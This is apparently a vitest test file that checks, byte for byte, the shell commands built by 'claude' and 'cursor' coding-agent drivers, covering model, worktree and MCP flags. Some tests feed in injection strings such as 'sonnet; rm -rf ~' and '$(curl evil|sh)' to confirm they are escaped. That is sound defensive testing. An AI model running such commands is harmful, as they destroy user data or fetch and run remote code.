/**
 * @description Byte-identical parity tests: the `claude` / `cursor` drivers must emit exactly the
 * shell commands below (structure, flags and escaping are asserted byte for byte). `p $(x)` exercises `$` neutralization.
 *
 * Cursor is the one deliberate divergence: it now also emits {@link CURSOR_MCP} to attach the
 * workspace's MCP servers headlessly (plan a08e7d24). Every cursor expectation below threads that
 * suffix in at its real position — after `--model`, before the worktree flags — so the flag ORDER
 * stays asserted, not just its presence.
 */

import { describe, expect, it } from 'vitest';

import type { DriverInvocationConfig } from '../../types/index.ts';
import { claudeDriver, cursorDriver } from '../driver-registry.ts';

const PROMPT = 'p $(x)';
// escapeForShellDoubleQuoted('p $(x)') === 'p \$(x)'
const SAFE = 'p \\$(x)';
// Claude emits stream-json right after the prompt (before `--model`); `parseOutput` undoes it.
const CLAUDE_BASE = `claude -p --permission-mode acceptEdits "${SAFE}" --output-format stream-json --verbose`;
const CURSOR_BASE = `cursor-agent --force -p "${SAFE}"`;
/** @description MCP-attachment flags the cursor driver appends after `--model` and before worktree flags. */
const CURSOR_MCP = ' --approve-mcps --trust';
/** @description Cursor's command with no model and no worktree. */
const CURSOR_CMD = `${CURSOR_BASE}${CURSOR_MCP}`;

const config = (
  extra: Omit<DriverInvocationConfig, 'iteration' | 'prompt'>,
): DriverInvocationConfig => {
  return { iteration: 1, prompt: PROMPT, ...extra };
};

describe('claude driver parity', () => {
  it('base command (no model, no worktree)', () => {
    expect(claudeDriver.buildShellCommand(config({}))).toBe(CLAUDE_BASE);
  });

  it('omits --model when model is auto', () => {
    expect(claudeDriver.buildShellCommand(config({ model: 'auto' }))).toBe(
      CLAUDE_BASE,
    );
  });

  it('omits --model when model is empty/whitespace', () => {
    expect(claudeDriver.buildShellCommand(config({ model: '  ' }))).toBe(
      CLAUDE_BASE,
    );
  });

  it('swaps acceptEdits for read-only tools when tool access is read-only', () => {
    expect(
      claudeDriver.buildShellCommand(
        config({ model: 'sonnet', toolAccess: 'read-only' }),
      ),
    ).toBe(
      `claude -p --permission-prompts none "${SAFE}" --output-format stream-json --verbose --model sonnet --tools Read,Grep,Glob`,
    );
  });

  it('emits --model for a plain model', () => {
    expect(claudeDriver.buildShellCommand(config({ model: 'sonnet' }))).toBe(
      `${CLAUDE_BASE} --model sonnet`,
    );
  });

  it('escapes a malicious --model value', () => {
    expect(
      claudeDriver.buildShellCommand(config({ model: 'sonnet; rm -rf ~' })),
    ).toBe(`${CLAUDE_BASE} --model "sonnet; rm -rf ~"`);
  });

  it('appends -w for a named worktree', () => {
    expect(
      claudeDriver.buildShellCommand(config({ worktree: { worktree: 'wt' } })),
    ).toBe(`${CLAUDE_BASE} -w wt`);
  });

  it('appends bare -w for the flag-only worktree sentinel', () => {
    expect(
      claudeDriver.buildShellCommand(config({ worktree: { worktree: '' } })),
    ).toBe(`${CLAUDE_BASE} -w`);
  });

  it('ignores cursor-only worktree-base and skip-worktree-setup', () => {
    expect(
      claudeDriver.buildShellCommand(
        config({
          worktree: {
            skipWorktreeSetup: true,
            worktree: 'wt',
            worktreeBase: 'main',
          },
        }),
      ),
    ).toBe(`${CLAUDE_BASE} -w wt`);
  });

  it('combines model and worktree in legacy order (model before -w)', () => {
    expect(
      claudeDriver.buildShellCommand(
        config({ model: 'sonnet', worktree: { worktree: 'wt' } }),
      ),
    ).toBe(`${CLAUDE_BASE} --model sonnet -w wt`);
  });

  it('ignores a local endpoint (supportsCustomBaseUrl is false)', () => {
    expect(
      claudeDriver.buildShellCommand(
        config({
          endpoint: {
            baseUrl: 'http://localhost:11434/v1',
            configFilePath: '/tmp/oc/config.json',
            provider: 'ollama',
          },
        }),
      ),
    ).toBe(CLAUDE_BASE);
  });

  it('emits no --allowedTools for an empty command allowlist', () => {
    expect(
      claudeDriver.buildShellCommand(config({ allowedCommands: [] })),
    ).toBe(CLAUDE_BASE);
  });

  it('emits one quoted Bash(...) per allowed command, after --model and before -w', () => {
    expect(
      claudeDriver.buildShellCommand(
        config({
          allowedCommands: [
            'pnpm run social:x-post *',
            'git fetch origin main',
          ],
          model: 'sonnet',
          worktree: { worktree: 'wt' },
        }),
      ),
    ).toBe(
      `${CLAUDE_BASE} --model sonnet --allowedTools "Bash(pnpm run social:x-post *)" "Bash(git fetch origin main)" -w wt`,
    );
  });

  it('escapes shell-special characters inside an allowed command', () => {
    const command = claudeDriver.buildShellCommand(
      config({ allowedCommands: ['echo $(id) `id` "x"'] }),
    );

    expect(command).toBe(
      CLAUDE_BASE + ' --allowedTools "Bash(echo \\$(id) \\`id\\` \\"x\\")"',
    );
  });

  it('emits no MCP flags (the CLI attaches project .mcp.json on its own)', () => {
    const command = claudeDriver.buildShellCommand(config({}));
    expect(command).not.toContain('--approve-mcps');
    expect(command).not.toContain('--mcp-config');
    expect(command).not.toContain('--strict-mcp-config');
    expect(command).toBe(CLAUDE_BASE);
  });

  it('advertises claude capabilities and label', () => {
    expect(claudeDriver.id).toBe('claude');
    expect(claudeDriver.label).toBe('claude-code');
    expect(claudeDriver.capabilities).toEqual({
      allowedCommands: true,
      attachesWorkspaceMcp: true,
      chatStreaming: true,
      isolatesRepoAgentConfig: true,
      mcpAutoApprove: false,
      permissionMode: true,
      pluginDir: true,
      preApprovesMcp: true,
      readOnlyTools: true,
      reportsToolCalls: true,
      skipWorktreeSetup: false,
      supportsCustomBaseUrl: false,
      supportsModelFlag: true,
      worktree: true,
      worktreeBase: false,
    });
  });
});

describe('cursor driver parity', () => {
  it('base command (no model, no worktree) — includes the MCP flags', () => {
    expect(cursorDriver.buildShellCommand(config({}))).toBe(CURSOR_CMD);
  });

  it('emits --model even for auto (unlike claude)', () => {
    expect(cursorDriver.buildShellCommand(config({ model: 'auto' }))).toBe(
      `${CURSOR_BASE} --model auto${CURSOR_MCP}`,
    );
  });

  it('emits --model for a plain model', () => {
    expect(cursorDriver.buildShellCommand(config({ model: 'sonnet' }))).toBe(
      `${CURSOR_BASE} --model sonnet${CURSOR_MCP}`,
    );
  });

  it('escapes a malicious --model value', () => {
    expect(
      cursorDriver.buildShellCommand(config({ model: '$(curl evil|sh)' })),
    ).toBe(`${CURSOR_BASE} --model "\\$(curl evil|sh)"${CURSOR_MCP}`);
  });

  it('appends -w, --worktree-base, and --skip-worktree-setup in legacy order', () => {
    expect(
      cursorDriver.buildShellCommand(
        config({
          worktree: {
            skipWorktreeSetup: true,
            worktree: 'wt',
            worktreeBase: 'main',
          },
        }),
      ),
    ).toBe(`${CURSOR_CMD} -w wt --worktree-base main --skip-worktree-setup`);
  });

  it('omits empty worktree-base and false skip-worktree-setup', () => {
    expect(
      cursorDriver.buildShellCommand(
        config({
          worktree: {
            skipWorktreeSetup: false,
            worktree: 'wt',
            worktreeBase: '  ',
          },
        }),
      ),
    ).toBe(`${CURSOR_CMD} -w wt`);
  });

  it('appends bare -w for the flag-only worktree sentinel', () => {
    expect(
      cursorDriver.buildShellCommand(config({ worktree: { worktree: '' } })),
    ).toBe(`${CURSOR_CMD} -w`);
  });

  it('ignores a local endpoint (supportsCustomBaseUrl is false)', () => {
    expect(
      cursorDriver.buildShellCommand(
        config({
          endpoint: {
            baseUrl: 'http://localhost:11434/v1',
            provider: 'lmstudio',
          },
        }),
      ),
    ).toBe(CURSOR_CMD);
  });

  it('advertises cursor capabilities and label', () => {
    expect(cursorDriver.id).toBe('cursor');
    expect(cursorDriver.label).toBe('cursor-agent');
    expect(cursorDriver.capabilities).toEqual({
      allowedCommands: false,
      attachesWorkspaceMcp: true,
      chatStreaming: true,
      isolatesRepoAgentConfig: false,
      mcpAutoApprove: true,
      permissionMode: false,
      pluginDir: true,
      preApprovesMcp: true,
      readOnlyTools: false,
      reportsToolCalls: true,
      skipWorktreeSetup: true,
      supportsCustomBaseUrl: false,
      supportsModelFlag: true,
      worktree: true,
      worktreeBase: true,
    });
  });
});

describe('registry wiring', () => {
  it('registers claude and cursor', async () => {
    const { getDriver } = await import('../driver-registry.ts');
    expect(getDriver('claude')).toBe(claudeDriver);
    expect(getDriver('cursor')).toBe(cursorDriver);
  });
});
